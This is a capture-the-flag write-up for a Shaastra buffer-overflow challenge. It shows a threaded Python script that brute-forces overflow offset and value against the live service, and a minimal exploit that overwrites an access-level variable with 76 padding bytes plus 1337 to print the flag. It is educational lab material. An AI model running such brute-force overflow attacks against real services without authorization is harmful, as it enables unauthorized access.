# ERROR 404! — How I Solved It Without the Binary

**Challenge:** `pwn/ERROR 404!` (Shaastra)  
**Category:** Pwn / Buffer overflow  
**Server:** `nc 34.100.195.217 5001`  
**Attached binary:** `err` *(download failed for me — see below)*

```text
Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}
```

Decoded, the flag reads: **“the cake was a lie, but the overflow was real.”** That joke turned out to be the whole challenge in one line — the scary-looking `404` was the lie, and the overflow was very real.

---

## 1. The intended path — and why I could not use it

The challenge description was short and confidently pointed me in one direction:

> *“Download the attached binary (`err`) to inspect how it works locally, then connect to the live service to get the flag: `nc 34.100.195.217 5001`.”*

The normal way to solve a challenge like this is obvious: download `err`, run `strings`, open it in Ghidra, find the username check and the `access_level` variable, measure the offset with a cyclic pattern, and overwrite that variable.

There was only one problem: **the binary would not download for me.**

I tried, and I had nothing local to reverse. At that point I had two choices — give up and wait, or treat the live service itself as the binary. Since the service was responding to plain text over a socket, I decided to interrogate it directly. Almost everything interesting in this writeup comes from that decision, which is also why my path probably looks different from writeups written by people who *did* get the binary.

## 2. First contact with the authentication gate

Connecting to the service gave me exactly one prompt:

```text
Enter your username:
```

Whatever I sent as a username, the server answered with the same short rejection and closed the connection:

```text
Error 404 !
```

Note the space before the exclamation mark — `Error 404 !` — small detail, but it became instantly recognizable in my brute-force results later. Any response that was *not* that exact string would stand out immediately.

The description added one more clue:

> *“Apparently only an administrator with the right access level can retrieve the secret file.”*

So the flag was not behind a password I needed to guess. It was behind an **access level** check. That reframed the whole challenge for me: the username prompt was probably just the front door, and the real lock was an integer variable somewhere nearby in memory.

## 3. My first hypotheses — and how they all failed

Like most people, I first took the `404` in the title at face value. I tried a whole family of “404 is the magic value” theories:

| Hypothesis | What I tried | Result |
|---|---|---|
| The admin username is literally something obvious | `admin`, `administrator`, `root`, `superadmin`, `sysadmin`, `404`, `error404` | `Error 404 !` every time |
| Access level = length of the username | Inputs of length 400, 403, **404**, 405, 408, 1337 | `Error 404 !` every time |
| Access level can be overwritten with the value 404 | `'A' * offset + pack('<I', 404)` for offsets 0–512 | `Error 404 !` every time |
| The check needs `admin` plus an overwritten access level | `admin` / `administrator` + null or `A` padding + packed `404`, offsets up to 1024 | `Error 404 !` every time |
| …maybe it accepts a second input (password/access level) | `admin` followed by `404` / `1` on a second line | Server closed after the first line |

Every single simple theory failed in exactly the same way. That uniform failure was itself information: the server had only **one** input, **one** failure message, and my guesses were not changing its decision at all.

Two more probing observations convinced me the vulnerability was an overflow:

- Sending an empty line made the server wait instead of answering, which looked like token-style reading (`scanf`-family behaviour) rather than a safe, bounded line read.
- Very long inputs (thousands of bytes) started producing inconsistent empty responses instead of the normal `Error 404 !` — the kind of flaky behaviour you expect when oversized input is corrupting memory it should not touch.

So I believed there *was* a buffer overflow. I just had not found the right combination of **offset** (how many padding bytes before the variable) and **value** (what the access level needed to become).

## 4. The mistake in my thinking: anchoring on “404”

Looking back, my first brute force was too loyal to the title. I brute-forced hundreds of offsets, but I only ever wrote the value `404` (and occasionally `1`). I had quietly assumed the challenge name was a hint about the required access level.

That assumption was the trap. The flag literally told me afterwards: *the cake was a lie*. The `404` was a joke error code the author plastered over a generic login failure — not a magic number I needed to write into memory.

Once I said that out loud to myself, the next step was obvious: keep the offset brute force, but stop guessing **one** value. Brute-force the value too.

## 5. The brute force that actually worked

My final brute force had two dimensions:

- **Offset:** 0 to 1100 bytes of `A` padding, step 1.
- **Access-level value (little-endian `int`):** `404`, `0x404` (1028), `1337`, `31337`, `1`, `42`, `10`, `9999`, `-1`, `0xdeadbeef`, `4040` — plus a few 64-bit variants.

That is over twelve thousand combinations. I ran them with a thread pool (about 40 workers), opening a fresh connection per attempt, because the service closes the connection after every login attempt anyway. The detection rule was beautifully simple: *anything that is not exactly `Error 404 !\n` is interesting.*

The core of the script was:

```python
import socket, struct, concurrent.futures

def trial(payload: bytes) -> bytes:
    s = socket.create_connection(("34.100.195.217", 5001), timeout=5)
    s.settimeout(2)
    s.recv(4096)                       # "Enter your username: "
    s.sendall(payload + b"\n")
    out = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            out += chunk
    except Exception:
        pass
    s.close()
    return out

def attempt(value: int, offset: int):
    payload = b"A" * offset + struct.pack("<I", value & 0xffffffff)
    out = trial(payload)
    if out not in (b"Error 404 !\n", b""):
        print("HIT", value, offset, out)
        return value, offset, out

values = [404, 1028, 1337, 31337, 1, 42, 10, 9999, -1, 0xdeadbeef, 4040]
jobs = [(v, off) for v in values for off in range(0, 1101)]

with concurrent.futures.ThreadPoolExecutor(max_workers=40) as ex:
    list(ex.map(lambda j: attempt(*j), jobs))
```

Somewhere in the middle of that run, one line appeared that was not `Error 404 !`:

```text
HIT val=1337 off=76
b"y0u'v3 g0t 1t ! Fl@g: Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}\n\n"
```

**Offset 76. Value 1337.** After thousands of identical failures, that single different response was the whole maze — sorry, the whole *gate* — opening.

## 6. The minimal exploit

Once the brute force told me the parameters, the actual exploit is almost embarrassingly short. Seventy-six padding bytes reach the access-level variable, and `1337` is the value it wants:

```python
import socket, struct

s = socket.create_connection(("34.100.195.217", 5001), timeout=5)
print(s.recv(4096))                                    # Enter your username:
s.sendall(b"A" * 76 + struct.pack("<I", 1337) + b"\n")
print(s.recv(4096))
```

Output:

```text
b"y0u'v3 g0t 1t ! Fl@g: Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}\n\n"
```

I re-ran this single payload on a fresh connection to confirm it was reproducible and not a fluke of the parallel brute force. It printed the same flag every time.

## 7. Why this works — my reconstruction of the binary

I never got to decompile `err`, so this part is my reconstruction from the black-box evidence, and I want to be honest about that distinction:

- The program reads the “username” into a stack buffer without properly bounding the length.
- Sitting **76 bytes** after the start of that input is an integer access-level variable.
- After reading the input, the program checks something equivalent to:

  ```c
  if (access_level == 1337) {
      // administrator: read and print the secret file
  } else {
      printf("Error 404 !\n");
  }
  ```

- Writing `1337` as a little-endian integer at offset 76 overwrites that variable before the check runs, so the program happily treats my `AAA...` username as an administrator and prints the secret file.

If I had the binary, Ghidra would have shown me this in about two minutes, and a cyclic pattern would have given me offset 76 directly. I consider that the *intended* solution. My black-box brute force was just the long way around the same door — but it forced me to understand *why* the exploit works instead of copying an offset out of a disassembler.

## 8. Lessons I took from this challenge

1. **A title can be a decoy.** I burned my first attempts trusting that `404` had to be the required access level. The flag’s own joke — *the cake was a lie* — was the author telling me the `404` was never real. The overflow was.
2. **When a download fails, the service is still a teacher.** A socket that returns one of only two responses (`Error 404 !` or something else) is a perfect oracle for brute forcing. I did not need the binary to learn the offset and value; I needed enough disciplined trials.
3. **Brute-force dimensions, not hunches.** My first brute force varied only the offset. The working one varied offset *and* value. If a parameter space is small (offsets × a handful of plausible magic values), enumerating it beats guessing cleverly.
4. **Uniform failures are still data.** The fact that *every* guess produced the identical `Error 404 !\n` told me there was one strict check, one input, and no partial progress to leak. That is exactly the situation where a systematic offset × value search shines.

In the end, this challenge was never really about finding a clever username. It was about realizing that the gatekeeper’s `Error 404 !` is just a sign on the door — and that 76 bytes of padding plus the number `1337` quietly change the lock itself.
